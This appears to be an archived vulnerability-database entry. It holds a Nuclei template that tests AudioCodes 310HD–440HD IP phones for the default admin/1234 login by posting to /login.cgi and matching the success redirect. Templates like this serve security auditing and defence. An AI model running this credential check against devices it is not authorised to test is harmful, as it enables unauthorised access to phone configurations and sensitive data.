---
title: 'audiocodes-default-login: AudioCodes 310HD, 320HD, 420HD, 430HD & 440HD - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AudioCodes
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/audiocodes/audiocodes-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Ok8ByO4Jxweuf5bD5tWD0qRBePTWfi0L0pvixooy4pQ6YNLF6h2Yu_6XWGbfc5lxsoqdD8eLTuLIY1yNM_CLDWSiRDCz2qjBkVlCOva3B8cJbowaNvwe_Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/audiocodes/audiocodes-default-login.yaml
- https://s4e.io/tools/audiocodes-310hd-320hd-420hd-430hd-440hd-default-login-scanner
- https://modemly.com/login-to-AudioCodes
- https://techdocs.audiocodes.com/session-border-controller-sbc/security/version-740/Content/Security/Change%20Default%20Management.htm
- https://www.audiocodes.com/media/14547/audiocodes-quick-reference-guide-restoring-ip-phone-to-factory-defaults.pdf
- https://wiki.voip.ms/article/Audiocodes_400HD
- https://www.audiocodes.com/media/y1zljbeb/400hd-series-ip-phone-administrators-manual-ver-2216-m20-generic-sip.pdf
- https://www.audiocodes.com/media/9627/ltrt-11939-430hd-and-440hd-ip-phone-for-microsoft-skype-for-business-users-manual-ver-301.pdf
- https://www.voipon.co.uk/documents/audiocodes_310_hd_admin_guide.pdf
- https://www.audiocodes.com/media/9768/ltrt-21941-420hd-ip-phone-with-genesys-sip-server-configuration-guide.pdf
---

# audiocodes-default-login: AudioCodes 310HD, 320HD, 420HD, 430HD & 440HD - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ok8ByO4Jxweuf5bD5tWD0qRBePTWfi0L0pvixooy4pQ6YNLF6h2Yu_6XWGbfc5lxsoqdD8eLTuLIY1yNM_CLDWSiRDCz2qjBkVlCOva3B8cJbowaNvwe_Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AudioCodes
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AudioCodes devices 310HD, 320HD, 420HD, 430HD & 440HD contain a default login vulnerability. Default login credentials were discovered. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: audiocodes-default-login

info:
  name: AudioCodes 310HD, 320HD, 420HD, 430HD & 440HD - Default Login
  author: d4vy
  severity: high
  description: AudioCodes devices 310HD, 320HD, 420HD, 430HD & 440HD contain a default login vulnerability. Default login credentials were discovered. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://wiki.freepbx.org/display/FPG/Supported+Devices-Audio+Codes#:~:text=Reset%20to%20Factory%20Defaults,-Press%20the%20Menu&text=Then%2C%20enter%20the%20Admin%20password,is%20%221234%22%20by%20default
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 1
  tags: iot,audiocodes,default-login,vuln

http:
  - raw:
      - |
        POST /login.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&psw={{url_encode(base64("{{password}}"))}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - "1234"
    unsafe: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "redirect('/mainform.cgi?go=mainframe.htm')"

      - type: word
        part: body
        negative: true
        words:
          - "Login failed. Check username and password"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a268ec475306e9e2fc315d2e4a075fefcd61a89f782d5e761433355647498c2e022006ef816272b75a2033606812b7e0805130493d9e4242f0a4b6f859e90fb66b69:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_audiocodes-default-login-audiocodes-310hd-320hd-420hd-430hd-440hd-default-login.yaml`](../../pocs/2025/2025_audiocodes-default-login-audiocodes-310hd-320hd-420hd-430hd-440hd-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/audiocodes/audiocodes-default-login.yaml
- https://s4e.io/tools/audiocodes-310hd-320hd-420hd-430hd-440hd-default-login-scanner
- https://modemly.com/login-to-AudioCodes
- https://techdocs.audiocodes.com/session-border-controller-sbc/security/version-740/Content/Security/Change%20Default%20Management.htm
- https://www.audiocodes.com/media/14547/audiocodes-quick-reference-guide-restoring-ip-phone-to-factory-defaults.pdf
- https://wiki.voip.ms/article/Audiocodes_400HD
- https://www.audiocodes.com/media/y1zljbeb/400hd-series-ip-phone-administrators-manual-ver-2216-m20-generic-sip.pdf
- https://www.audiocodes.com/media/9627/ltrt-11939-430hd-and-440hd-ip-phone-for-microsoft-skype-for-business-users-manual-ver-301.pdf
- https://www.voipon.co.uk/documents/audiocodes_310_hd_admin_guide.pdf
- https://www.audiocodes.com/media/9768/ltrt-21941-420hd-ip-phone-with-genesys-sip-server-configuration-guide.pdf
